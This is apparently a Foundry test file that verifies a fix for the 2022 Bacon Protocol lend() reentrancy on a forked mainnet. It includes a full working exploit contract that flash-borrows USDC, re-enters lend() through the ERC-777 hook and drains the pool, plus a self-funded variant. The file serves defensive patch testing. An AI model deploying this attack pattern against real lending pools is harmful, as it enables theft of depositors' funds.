// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

// Patch verification for the Bacon Protocol lend() reentrancy (March 2022).
//
// The pool proxy 0xb891...1F62 delegatecalls the Pool4 logic 0x781a...D07D, which has no
// verified source on Etherscan. Pool4.sol is published in Bacon's verified Pool8 source set
// (0xf53f...b31f); patch/build-runtime.py checks that it reproduces the deployed runtime and
// compiles the patched copy (patch/src/contracts/PoolCore/Pool4.sol) into
// patch/runtime/<impl>.hex, which this test etches over the logic contract.
//
// The fix is Pool8's lend(): compute the new pool tokens, add the deposit to poolLent, and
// only then _mint() (whose ERC-777 tokensReceived hook hands control to the receiver).
//
// Run: _shared/run_poc.sh 2022-03-Bacon_exp -vv

interface IBaconPool {
    function lend(uint256 amount) external returns (uint256);
    function redeem(uint256 amount) external;
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

interface IUSDC {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}

interface IPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IERC1820 {
    function setInterfaceImplementer(address account, bytes32 interfaceHash, address implementer) external;
}

address constant PAIR = 0xB4e16d0168e52d35CaCD2c6185b44281Ec28C9Dc;
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant POOL = 0xb8919522331C59f5C16bDfAA6A121a6E03A91F62;
address constant IMPL = 0x781ad73f140815763d9A4D4752DAf9203361D07D;
address constant ERC1820 = 0x1820a4B7618BdE71Dce8cdc73aAB6C95905faD24;
bytes32 constant TOKENS_RECIPIENT_HASH = keccak256("ERC777TokensRecipient");

/// The attack from test/Bacon_exp.sol (ContractTest), moved into its own contract so it can
/// run against both versions: flash-borrow 6.36M USDC, lend 2.12M and re-enter lend() twice
/// from the ERC-777 tokensReceived hook, redeem everything, repay the pair, keep the rest.
contract BaconAttacker {
    uint256 count;
    address immutable beneficiary;

    constructor(address _beneficiary) {
        beneficiary = _beneficiary;
        IERC1820(ERC1820).setInterfaceImplementer(address(this), TOKENS_RECIPIENT_HASH, address(this));
    }

    function run() external {
        IPair(PAIR).swap(6_360_000_000_000, 0, address(this), new bytes(1));
    }

    function uniswapV2Call(address, uint256 amount0, uint256, bytes calldata) external {
        IUSDC(USDC).approve(POOL, 10_000_000_000_000_000_000);
        IBaconPool(POOL).lend(2_120_000_000_000);
        IBaconPool(POOL).redeem(IBaconPool(POOL).balanceOf(address(this)));
        IUSDC(USDC).transfer(msg.sender, ((amount0 / 997) * 1000) + 10 ** IUSDC(USDC).decimals());
        IUSDC(USDC).transfer(beneficiary, IUSDC(USDC).balanceOf(address(this)));
    }

    function tokensReceived(address, address, address, uint256, bytes calldata, bytes calldata) external {
        count += 1;
        if (count <= 2) {
            IBaconPool(POOL).lend(2_120_000_000_000);
        }
    }
}

/// Same re-entrant lend pattern, but with the attacker's own USDC instead of a flash loan, so
/// the patched round trip can be measured instead of reverting at the flash repayment.
contract SelfFundedReentrantLender {
    uint256 count;

    constructor() {
        IERC1820(ERC1820).setInterfaceImplementer(address(this), TOKENS_RECIPIENT_HASH, address(this));
    }

    function run(uint256 amount) external {
        IUSDC(USDC).approve(POOL, type(uint256).max);
        IBaconPool(POOL).lend(amount);
        IBaconPool(POOL).redeem(IBaconPool(POOL).balanceOf(address(this)));
    }

    function tokensReceived(address, address, address, uint256, bytes calldata, bytes calldata) external {
        count += 1;
        if (count <= 2) {
            IBaconPool(POOL).lend(2_120_000_000_000);
        }
    }
}

contract BaconPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x781ad73f140815763d9a4d4752daf9203361d07d.hex";
    uint256 constant LEND = 2_120_000_000_000; // 2.12M USDC

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_326_931);
        vm.label(POOL, "Bacon pool (proxy)");
        vm.label(IMPL, "Pool4 logic");
        vm.label(USDC, "USDC");
        vm.label(PAIR, "USDC/WETH pair");
    }

    function _applyPatch() internal {
        vm.etch(IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Pool4.poolLent is storage slot 104 (solc storage layout of the verified Pool4). The
    /// getContractData() getter cannot be used here: it calls poolUtilsAddress, which is unset.
    function _poolLent() internal view returns (uint256) {
        return uint256(vm.load(POOL, bytes32(uint256(104))));
    }

    /// Control: on the original logic the re-entrant lends mint extra pool tokens and redeem drains the pool.
    function test_vulnerable_reentrantLendDrainsPool() public {
        address profit = makeAddr("profit");
        uint256 poolUsdcBefore = IUSDC(USDC).balanceOf(POOL);

        BaconAttacker attacker = new BaconAttacker(profit);
        attacker.run();

        uint256 gained = IUSDC(USDC).balanceOf(profit);
        emit log_named_decimal_uint("vulnerable: attacker profit (USDC)", gained, 6);
        emit log_named_decimal_uint("vulnerable: pool USDC before", poolUsdcBefore, 6);
        emit log_named_decimal_uint("vulnerable: pool USDC after", IUSDC(USDC).balanceOf(POOL), 6);
        assertEq(gained, 957_786_585_605, "same profit as the original PoC");
        assertEq(IUSDC(USDC).balanceOf(POOL), poolUsdcBefore - (gained + 19_138_412_000), "pool pays profit + flash fee");
    }

    /// Patched: the same flash-loan attack reverts; the pool keeps its USDC and its accounting.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        address profit = makeAddr("profit");
        uint256 poolUsdcBefore = IUSDC(USDC).balanceOf(POOL);
        uint256 lentBefore = _poolLent();
        uint256 supplyBefore = IBaconPool(POOL).totalSupply();

        BaconAttacker attacker = new BaconAttacker(profit);
        // Fair-priced pool tokens redeem for at most the 6.36M lent, so the flash repayment
        // (6.36M + 0.3% fee) fails for lack of USDC and the whole swap unwinds.
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker profit (USDC)", IUSDC(USDC).balanceOf(profit), 6);
        emit log_named_decimal_uint("patched: pool USDC", IUSDC(USDC).balanceOf(POOL), 6);
        assertEq(IUSDC(USDC).balanceOf(profit), 0, "attacker gets nothing");
        assertEq(IUSDC(USDC).balanceOf(POOL), poolUsdcBefore, "pool keeps its USDC");
        assertEq(_poolLent(), lentBefore, "poolLent unchanged");
        assertEq(IBaconPool(POOL).totalSupply(), supplyBefore, "no pool tokens minted");
    }

    /// Patched: re-entering lend() from the hook with real money now only buys fairly priced
    /// pool tokens; the round trip returns at most what was put in (vs a large gain before).
    function test_patched_reentrantLendIsFairlyPriced() public {
        uint256 snap = vm.snapshotState();
        uint256 seed = 3 * LEND;

        SelfFundedReentrantLender v = new SelfFundedReentrantLender();
        deal(USDC, address(v), seed);
        v.run(LEND);
        uint256 vulnerableOut = IUSDC(USDC).balanceOf(address(v));
        emit log_named_decimal_uint("vulnerable: 6.36M in, USDC out", vulnerableOut, 6);
        assertGt(vulnerableOut, seed, "original logic pays out more than was lent");

        vm.revertToState(snap);
        _applyPatch();
        SelfFundedReentrantLender p = new SelfFundedReentrantLender();
        deal(USDC, address(p), seed);
        uint256 lentBefore = _poolLent();
        p.run(LEND);
        uint256 patchedOut = IUSDC(USDC).balanceOf(address(p));
        emit log_named_decimal_uint("patched: 6.36M in, USDC out", patchedOut, 6);
        assertLe(patchedOut, seed, "no more than was lent comes back");
        // redeem() prices pool tokens with 6-digit precision (unchanged by the patch), so the
        // round trip loses a few parts per ten million; that USDC stays in the pool.
        assertApproxEqRel(patchedOut, seed, 1e12, "within 0.0001% of the deposit");
        assertEq(_poolLent(), lentBefore + (seed - patchedOut), "poolLent keeps only the rounding");
    }

    /// Patched: an honest lender gets pool tokens at the current price and can redeem them.
    function test_patched_lendAndRedeemStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 100_000e6;
        deal(USDC, alice, amount);

        uint256 lentBefore = _poolLent();
        uint256 supplyBefore = IBaconPool(POOL).totalSupply();
        uint256 expected = amount * supplyBefore / lentBefore;

        vm.startPrank(alice);
        IUSDC(USDC).approve(POOL, amount);
        uint256 minted = IBaconPool(POOL).lend(amount);
        assertEq(minted, expected, "proportional pool tokens");
        assertEq(IBaconPool(POOL).balanceOf(alice), expected);
        assertEq(_poolLent(), lentBefore + amount, "poolLent credited");
        assertEq(IBaconPool(POOL).totalSupply(), supplyBefore + expected);

        // redeem() (unchanged) prices tokens as poolLent * 1e6 / totalSupply, then scales back.
        uint256 tokenPrice = _poolLent() * 1e6 / IBaconPool(POOL).totalSupply();
        uint256 expectedBack = minted * tokenPrice / 1e6;
        IBaconPool(POOL).redeem(minted);
        vm.stopPrank();

        uint256 back = IUSDC(USDC).balanceOf(alice);
        emit log_named_decimal_uint("patched: alice lent", amount, 6);
        emit log_named_decimal_uint("patched: alice redeemed", back, 6);
        assertEq(back, expectedBack, "redeem pays the priced amount");
        assertApproxEqRel(back, amount, 1e12, "within 0.0001% of the deposit");
        assertEq(IBaconPool(POOL).balanceOf(alice), 0);
    }
}
